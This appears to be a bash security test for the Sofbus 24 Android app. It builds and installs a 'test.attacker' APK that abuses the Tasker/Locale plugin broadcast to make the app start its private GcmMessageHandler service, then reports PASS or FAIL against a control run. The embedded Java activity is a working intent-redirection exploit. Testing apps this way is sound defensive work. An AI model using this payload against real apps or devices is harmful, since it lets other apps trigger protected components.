#!/usr/bin/env bash
PREF_KEY=x
# Can an ordinary app make Sofbus 24 start its own private service through the plugin receiver?
set -uo pipefail
adb(){ timeout 60 "$(type -P adb)" "$@"; }
P=bg.znestorov.sofbus24.main; O=device-out; mkdir -p $O/a; SDKD=$ANDROID_HOME
BT=$(ls -d $SDKD/build-tools/* | sort -V | tail -1); J=$(ls -d $SDKD/platforms/android-3* | sort -V | tail -1)/android.jar
adb root >/dev/null; sleep 3; adb wait-for-device; adb install -r apk/*.apk >/dev/null || exit 1
R=$(adb shell cmd package query-receivers --brief -a com.twofortyfouram.locale.intent.action.FIRE_SETTING 2>/dev/null | grep -oE "$P/[A-Za-z0-9_.]+" | head -1)
echo "INFO receiver ${R:=none}"
cd $O/a
cat > AndroidManifest.xml <<M
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="test.attacker"><uses-sdk android:minSdkVersion="24" android:targetSdkVersion="34"/><queries><package android:name="$P"/></queries><application><activity android:name=".A" android:exported="true"/></application></manifest>
M
cat > A.java <<M
package test.attacker;
public class A extends android.app.Activity {
  protected void onCreate(android.os.Bundle b) { super.onCreate(b);
    String t = "net.dinglisch.android.tasker";
    android.content.Intent c = new android.content.Intent();
    c.putExtra(t + ".EXTRA_CALL_SERVICE_PACKAGE", "$P");
    c.putExtra(t + ".EXTRA_CALL_SERVICE", "bg.znestorov.sofbus24.main.GcmMessageHandler");
    c.putExtra(t + ".EXTRA_CALL_SERVICE_FOREGROUND", false);
    android.content.Intent i = new android.content.Intent("com.twofortyfouram.locale.intent.action.FIRE_SETTING");
    i.setComponent(android.content.ComponentName.unflattenFromString("$R"));
    i.putExtra(t + ".extras.COMPLETION_INTENT", c.toUri(android.content.Intent.URI_INTENT_SCHEME));
    try { startService(new android.content.Intent().setClassName("$P", "bg.znestorov.sofbus24.main.GcmMessageHandler")); android.util.Log.i("ATTACK", "direct start allowed"); }
    catch (Exception e) { android.util.Log.i("ATTACK", "direct start refused: " + e.getClass().getSimpleName()); }
    sendBroadcast(i); android.util.Log.i("ATTACK", "sent"); } }
M
mkdir -p cls && javac -nowarn --release 8 -cp $J -d cls A.java 2>&1 | grep -v warning; $BT/d8 --min-api 24 --output . cls/test/attacker/*.class
$BT/aapt2 link -o u.apk -I $J --manifest AndroidManifest.xml && zip -q u.apk classes.dex && $BT/zipalign -f 4 u.apk z.apk
keytool -genkeypair -keystore k -storepass android -keypass android -alias a -dname CN=a -keyalg RSA -validity 99 2>/dev/null
$BT/apksigner sign --ks k --ks-pass pass:android --out a.apk z.apk; adb install -r a.apk; cd - >/dev/null
stats(){ adb shell dumpsys procstats --details $P 2>/dev/null | grep -A6 'Service.*GcmMessageHandler' | tr -s ' '; }
live(){ adb shell dumpsys activity services $P | grep -c 'ServiceRecord.*GcmMessageHandler'; }
# Poll while the action runs, and read the service statistics afterwards
watch(){ seen=0; ( "$@" ) & for i in $(seq 40); do [ "$(live)" -gt 0 ] && seen=$((seen+1)); sleep 0.1; done; wait; }
hits(){ local s; s=$(stats); [ -n "$s" ] && echo 1 || echo 0; }
adb logcat -b all -c
adb shell monkey -p $P -c android.intent.category.LAUNCHER 1 >/dev/null 2>&1; sleep 8
echo "== attack"
adb logcat -b all -c; echo "INFO hits before $(hits)"; watch adb shell am start -n test.attacker/.A; sleep 9; stats | head -6
adb logcat -d -s ATTACK:I | tail -3; h=$(( $(hits) + seen ))
[ $h = 0 ] && echo "PASS private service not started" || echo "FAIL private service started by another app ($h)"
echo "== control afterwards"
adb shell dumpsys procstats --clear >/dev/null 2>&1
echo "INFO hits before $(hits)"; echo "INFO reset"; watch adb shell am startservice -n $P/bg.znestorov.sofbus24.main.GcmMessageHandler; stats | head -6; h0=$(( $(hits) + seen ))
[ $h0 -gt 0 ] && echo "PASS control detects a start ($h0)" || echo "FAIL control detects nothing, the test is invalid"
adb logcat -d > $O/logcat.txt; rm -rf $O/a; exit 0
